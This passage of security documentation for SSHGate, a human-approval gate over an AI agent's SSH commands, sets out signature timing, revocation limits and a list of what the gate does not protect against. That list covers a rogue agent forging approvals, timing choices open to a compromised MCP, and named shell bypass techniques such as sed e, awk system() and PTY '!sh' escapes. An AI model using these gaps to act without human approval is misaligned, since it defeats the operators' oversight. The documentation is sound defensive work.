  `/cancel`, `/renotify`, and hosted `/ui/live`, `/ui/v2/request/{handle}`, and
  `POST /ui/v2/request/{handle}/revoke`) address v2 records by derived record
  handle and refuse ambiguous matches.
- **No async secret-reveal (OQ2).** `run` with `async:true` and `reveal:true` is
  refused at the MCP input boundary (`oq2:reject`), and `run_batch` has no
  `reveal` input field at all (unknown `reveal` is rejected at schema
  validation), so raw unredacted reveal output is never written through MCP to
  the executor's durable job or body files. Use synchronous `run(reveal:true)`
  when a raw value must be inspected.
- **Synchronous validity (OQ1) and signature clock skew (`sigwire.MaxClockSkew`,
  spec §1.4 item 5).**
  Synchronous requests carry `requested_validity_seconds = 300`, and the signer
  freezes `min(requested, configured)` (floor 300 s), so unanswered sync cards
  expire with the call. Signer stamps use the signer's wall clock, and the
  current gate enforces `now < exp`, `exp − ts ≤ 300 s`, and
  `now ≥ ts − 30 s` (`sigwire.MaxClockSkew`, `src/gate/verify.go:88-104`,
  capping admissibility at 330 s of gate time). Older deployed gates without the
  `ErrNotYetValid` future-TS check accept signatures minted by a fast signer
  clock until `exp`; updating those hosts via `update_gate` closes that gap, and
  the signer's own release check (`decided_at ≤ now + 5 s`, or `minted_at ≤
  now + 5 s` on repeat Claims of a pickup record) prevents v2 from releasing
  future-dated signatures after a clock correction.
- **Sign at pickup and pickup-window exposure (v0.4 SLC-10).** For v0.4 clients
  that set `mint_at_pickup` (bound into `plan_hash` and the approver challenge),
  nothing is signed at approval: the first Claim mints at `TS = minted_at` (its
  wall reading truncated to the second, write-once; hosted pre-mint bounded to
  `[trunc(now) − 5 s, now + 5 s]` and `< claim_end`), within a signer-fixed
  60 s pickup window (`PickupWindowSeconds = 60`). A request that an agent makes
  itself (T12) has 15 minutes instead, so up to 16.5 minutes lie between the tap and
  the last admission. Approvers may shorten
  validity via presets (`{15, 30, 60, 120}` s for pickup execution approvals;
  `{900, 3600, 14400}` s for standing grants; minimum across deciding
  approvals; never widens; `Held` nominal = `effTTL_k`). **Pickup exposure
  (T1):** an attacker controlling the agent's MCP cannot approve, set or raise
  a cap, lengthen `PickupSeconds`, or list/revoke live approvals (no new agent
  tool beyond `revoke_grant`), **but** it gains the choice of when the
  signature clock starts inside the 60 s pickup window. Worst-case wall time from
  human tap to last gate admission therefore rises from **90 s** to **150 s**
  for an uncapped write (`60 s pickup + 60 s TTL + 30 s gate skew`, or 105 s
  with a 15 s cap) and from **330 s** to **390 s** for an uncapped update or
  transfer (`60 + 300 + 30`). In return, nothing is signed before pickup (so
  revoking before pickup is complete), signature bytes remain absent from the
  signer store during that window, and a slow honest executor does not receive
  sets that are already stale. Omitting `mint_at_pickup` keeps stricter legacy
  timing (`TS = decided_at`).
- **Revoking live approvals and residual after revoke (v0.4 SLC-10).**
  Approvers can list and revoke live approvals and grants (Telegram `/live` and
  `/revoke`; hosted `/ui/live` and `POST /ui/v2/request/{handle}/revoke`).
  - **Immediate and complete:** an approved pickup record not yet picked up
    (nothing was ever signed; Claim answers `materialization_error{revoked}`),
    an unclaimed legacy record, a live standing grant (blocks future auto-signs
    and unclaimed grant-decided records), and a signed record whose Claim
    answer was lost in transit (the signer erases its copy and repeat Claims
    answer `expired`).
  - **Residual — already signed and delivered** to the MCP (sync), the executor
    (async) or the agent itself (T12): **the signer cannot stop it.** Delivered envelopes stay admissible
    at the offline gate until `exp` (at most once on a v0.4+
    gate, which enforces single-use admission via its local nonce ledger;
    replayable within the window on pre-v0.4 gates), bounded by **`≤ effTTL_k`
    from pickup + 30 s gate skew** — at most **90 s** for an uncapped write
    (**45 s** with a 15 s cap) and **330 s** for an uncapped update or
    transfer. A command already started on the remote host is never stopped.
    A gate-side revocation check (the gate verifies offline with no channel to
    the signer) and a cooperative per-step client stop (which only helps an
    honest client) are deliberately out of scope.
  - On Telegram, `/live` and `/revoke` sit behind the allowlisted private-DM
    command gate (E64), and `/live` issues a multi-use per-item revoke snapshot
    (up to 20 items, 5-minute TTL, each item consumable once, bound to a
    server-side challenge).
  - On hosted, revoke checks the session user row's role (`operator` or
    `admin`) fail-closed inside the transaction, and under `--require-step-up`
    requires a step-up code or live 5-minute cancel grace (`cancelStepUp`,
    ADM-L D2), closing stolen-cookie DoS revokes under step-up.
  - **Signer-first upgrade and no downgrade (C1).** Signers must upgrade before
    v0.4 clients (`sshgate-mcp` and `sshgate-executor`), which fail closed
    against older signers with no fallback; never downgrade a signer while
    v0.4-shaped records (`pickup_seconds`, `minted_at`, `validity_cap_seconds`,
    `revoked_at` on execution kinds, `mint_at_pickup`, or mint reason `revoked`)
    are live.
- **Signature confidentiality (E28, SA-3).** Signature bytes are never written
  to SSH or MCP error messages, executor job records, output body files,
  reports, or logs. That an agent never holds one is true only for the sshgate MCP
  server and the executor: an agent that asks the signer itself gets the signed line
  (T12). The executor re-claims signatures from the signer while the
  window is open and drops held sets immediately at the last signed step's
  `Start`, a K16 check failure, job finality, or process exit.
- **Uncertain storage commits and single-process ownership (SA-8, SA-1 rule 1).**
  One process owns each local store directory (`journal_root`, `executor/`,
  `executor-bodies/`) via non-blocking `flock` on a local filesystem for its
  entire life; a second process, a non-local filesystem without working `flock`,
  or unsafe directory permissions refuses startup and names the directory. An
  unexpected directory entry refuses startup on the executor naming the entry;
  on the local signer it fails store reopen, logs the entry, and keeps the
  signer in degraded `lifecycle_unavailable` (refusing all v2 commands
  fail-closed while retrying reopen; v1 keeps serving). An uncertain storage
  commit restarts the store's owner and fails closed: the local signer drops the
  generation (and all standing grants), answers `storage_uncertain`, and reopens
  from the held inode; the executor exits non-zero so the next epoch marks any
  marked in-flight step (marker committed without a result) `indeterminate` and
  never re-dispatches it.
- **Clocks, write-once closures, and replay (SA-1 rule 3, §1.4 item 6, R-2).**
  - Time-based closures (`expired`, `window_closed`, erased signatures) are
    committed write-once facts, so no clock step reopens what was shown.
  - Standing grants and held signature sets end at the **first** of their
    wall-clock deadline and their elapsed (`CLOCK_BOOTTIME` on Linux) deadline,
    so neither a wall-clock step back nor laptop suspend extends them. *(Note on
    older releases, §1.4 item 6: shipped v1 signers checked v1 grant expiry on
    Go's monotonic clock, which pauses during Linux suspend and therefore
    extended v1 grants across sleep; in this build v1 `sign` spends no grant
    under OQ3 (b).)*
  - After a wall-clock step back of more than 24 hours, an exact replay of a
    request that both the signer and executor have already deleted is accepted
    only as a **new** request, which still requires a fresh human tap or a live
    standing grant (SA-1 rule 3, R-2).
- **Gate-side audit log tamper resistance.** The gate writes one append-only,
  `fsync`-backed JSON line per command to `~/.sshgate-gate/audit.log` (or the
  path in `~/.sshgate-gate/audit-path`, level from `audit-level`, default
  `all+meta`). By default the file is owned by the gate's run-as user; stronger
  tamper-resistance (pointing `audit-path` at a separate `sshgate-audit` user
  directory, `chattr +a`, or syslog/journald) stays a manual admin step. Because
  unsigned reads run inside the read jail (read-only host filesystem), the agent
  cannot rewrite or truncate the audit log or change `audit-level`/`audit-path`
  without a human-approved signed write (on hosts without the jail, the
  classifier still routes writes to approval).

## What SSHGate does NOT protect against (be honest)

- **A privileged rogue agent on the same machine (Tier 2 local signer).** If the
  agent can escalate to root or to the signer's user, it can read the
  key and forge approvals. Use the hosted signer (Tier 3) when you need a hard
  guarantee. (`design.md` §"What the design
  protects against, and what it does not".)
- **The read-path classifier residual.** Most historically-catalogued read-only
  bypasses are now closed or fail closed in the live classifier (`sed e`,
  `find -fprintf`, env-var smuggling, awk `system()`; multiplexers and wrapper
  binaries are non-allowlisted). The tracked **structural** gap that remains is an
  *unlisted* GNU long-option abbreviation. On a host with the read jail, a read
  that slips through this way still cannot change host files, reach Unix-socket
  daemons or touch other processes, and it has network only where the host is
  pinned `net=allow`; on a host without the jail it runs classifier-only.
  (`security-readonly-bypass.md`
  §"Security research — read-only gate bypass landscape", opening "Status
  update (2026-07)" callout, and
  §"Bypass categories cross-referenced with SSHGate"; `FUTURE.md`
  §"Operator-facing limitations (known and documented)", item 12, and
  §"Read-only gate hardening (deferred MINORs/MAJORs from security research)".)
  Do not read this as "solved"; read it as "default-deny + a standing regression
  corpus + the jail where available, with one known structural hole".
- **Reads that do harm without writing a file** — network use, the residuals in
  the read-jail section above, and everything on a host without the jail.
- **Other processes of the same user, while a read runs.** The jail's user
  namespace belongs to the SSH user, and `execve` makes the jailed command
  dumpable again, so the seal on the gate cannot extend to it. While a jailed
  read runs, any process of that user outside the jail (another SSH session, a
  signed write, a cron job) can read the command's environment, a copy of the
  gate's, and open its stdout or stderr through `/proc/<pid>/fd` to write bytes
  that the gate then forwards to the agent as the read's output. Code already
  running as that user is outside what SSHGate protects; the read's own jail
  stops it from doing this to other processes.
- **PTY-based escapes and `~/.ssh/rc` execution at the `authorized_keys` layer —
  closed.** The forced-command entry leads with `restrict` (the OpenSSH ≥ 7.2
  deny-all catch-all) and additionally pins
  `no-pty,no-port-forwarding,no-X11-forwarding,no-agent-forwarding`
  (`commandForcingFmt` in `src/mcp/tools/authorizedkeys.go`, golden-pinned by a
  test). `restrict` also denies `~/.ssh/rc` execution (`no-user-rc`) — so even if
  an agent ever landed a write to `~/.ssh/rc`, sshd will not run it as a shell
  before the forced command — and auto-includes any future OpenSSH restriction. A
  third-party SSH client holding the key can no longer request a PTY, so
  `less`/`man`/`vim` cannot be turned interactive for an `!sh` escape. Enforced at
  that layer. (`FUTURE.md`
  §"Operator-facing limitations (known and documented)", item 13.)
- **A compromised gate binary.** The gate is the on-remote trust anchor for
  signature verification, the read jail and redaction. A gate replaced through a
  non-SSHGate channel defeats all three. The verified release channel (committed
  `dist/gate/` binary + published `.sha256` + the reproducible-build CI check)
  exists so the operator can confirm the bytes they deploy; it does not defend a
  host already compromised out-of-band. (`FUTURE.md` limitation #6.)
- **Redaction is defense-in-depth, not a perimeter.** Inline secret redaction
  scrubs secret-shaped output before it reaches the agent, but it is byte-level
  filtering *after* the read happened, with a known false-negative floor
  (bare-hex and short unnamed secrets). The read jail does not hide readable
  secrets either: it stops changes, not reads. (`FUTURE.md` §"Operator-facing
  limitations (known and documented)".)
- **A stranger locking a hosted account out of code sign-in (Tier 3).** Each
  account gets ten wrong TOTP codes per bucket, one back every 2.4 hours, which
  holds guessing one account to about 1% a year per bucket. The price: anyone
  who knows an account name can keep that person from signing in by code with
  ten requests a day, and so from approving, denying or cancelling unless they
  are already signed in. It is selective: an attacker can lock the careful
  approvers and leave the quick one. A passkey is not touched by the lock: with
  one registered on the page "Passkeys", a person can still sign in and approve.
  Without one, the only way out is `--clear-totp-lock` on the server
  (`src/signer-server/README.md` §"Sign-in lockout").
  Account names are not secret: a locked account answers 429 where an unknown
  name answers 401, and the time of the answer usually tells a real name from
  the first wrong code, because a counted code is a synced write (a malformed
  code shows a smaller gap without spending a try). The number of 401s before
  the 429, with its `Retry-After`, also shows how many wrong codes the account
  had in the past day and roughly when, and that it has a TOTP factor. The
  agent machine already learns approvers' names from `approved_by_user`. A
  per-address bucket would hide this but multiplies the guessing budget, and
  a decoy bucket for unknown names grows without bound, so neither is used.
- **A flood of sign-in requests (Tier 3).** The per-minute limit on sign-in
  keeps one table of at most 4,096 live keys, keying IPv6 clients by their `/64`
  prefix so a single `/64` shares one address bucket. Each request from a new
  IPv4 address or IPv6 `/64` with a new account name adds two keys, so about
  2,048 distinct sources a minute fill the table. While it is full, a sign-in from
  an address or name not already in it is refused, so in practice nobody can
  sign in. It fails closed: nothing is approved. Signed-in actions (approve,
  deny, cancel, policy votes, factor changes) are limited per account in a
  table of their own that only a session can add to, so the flood does not
  reach people already signed in.
- **A session thief locking its victim's approvals (Tier 3).** The second
  bucket, for codes a signed-in person enters (approve, deny, cancel, revoke,
  factor changes, policy votes), is closed to strangers but not to whoever holds
  a stolen session: ten wrong step-ups empty it, and the real person cannot
  approve, deny, cancel or revoke with a code until 2.4 hours after the thief
  stops. A passkey still works, except for policy votes, which take codes only.
  The person's own typos do the same.
- **A standing grant that you wouldn't give without the AI check (v0.4).** The check
  stops some wrong requests. It is no wall, and one that passes it runs without you (T13).
- **Post-delivery revoke residual (v0.4 SLC-10).** Revoking a live approval
  after signatures have already been minted and delivered to the MCP, the
  executor or an agent that asked itself (T12) cannot recall them: the gate verifies offline with no revocation
  channel to the signer, so delivered envelopes remain admissible until `exp`
  (`≤ effTTL_k` from pickup + 30 s gate skew: up to 90 s for an uncapped write,
  45 s with a 15 s cap, 330 s for an uncapped update or transfer), and a
  command already started on the remote host is never stopped. Revocation is
  complete only before pickup/claim (nothing signed), for live grants' future
  auto-signs and unclaimed grant-decided records, or when the Claim response
  was lost in transit (signer copy erased).
- **Hosted cancel and revoke depend on the clock (Tier 3, step-up on).** A
  cancel's code is a clock reading checked against the admin's `session` bucket.
  With the server clock off by more than 90 seconds, or that bucket empty, no
  code can cancel until the clock is fixed, 2.4 hours pass, or someone
  runs `--clear-totp-lock`. A passkey still can; without one, pending requests then
  end only by expiry. One
  verified code covers its session's cancels for five minutes of monotonic time,
  held in memory only, so a stolen session inside that window can cancel
  without a code. Because monotonic time pauses if the host suspends, a suspend
  can stretch the five-minute grace in wall time up to the session's wall-clock
  expiry (which still ends the session). **(v0.4 SLC-10)** Hosted revoke
  (`POST /ui/v2/request/{handle}/revoke`) under `--require-step-up` shares this
  exact step-up bucket and five-minute monotonic cancel grace (no-op checks run
  first so they spend no code). Cancel and revoke only end requests or live
  authority; neither ever approves one.

## The trust the operator machine holds

Even at Tier 2, the operator's laptop is inside the trust boundary: it
holds the signing key (under a separate Unix user), the server registry (which
hosts the agent may reach), the staged gate bytes that `update_gate` pushes, and
the Telegram bot token. Provisioning — *defining* which machines the agent can
reach — is deliberately **human-only** and off the agent's tool surface, so the
agent can never expand its own reach; it only operates within boundaries a human
established (`design.md` §"Provisioning: control plane vs data plane"). A
compromise of the laptop is therefore a compromise of the Tier-2 boundary.
Tier 3 is for operators who need the key off the agent's machine entirely.

## Where to read more

- [`design.md`](design.md) — full architecture, the three install tiers, the read
  jail's place in the gate, and the protected/not-protected list this page
  condenses.
- [`approval-architecture.md`](approval-architecture.md) — why the boundary is
  *where the signer runs*, and the current approval surface for each tier.
- [`security-readonly-bypass.md`](security-readonly-bypass.md) — the read-only
  bypass landscape and per-item CLOSED/open status.
- [`BUILD-PLAN.md`](BUILD-PLAN.md) — what each release holds (including all
  seven read-jail phases) and the work items that come next.
- [`TESTING.md`](TESTING.md) — how the jail's protections are proved.
- [`FUTURE.md`](FUTURE.md) — the honest limitations list and deferred directions.
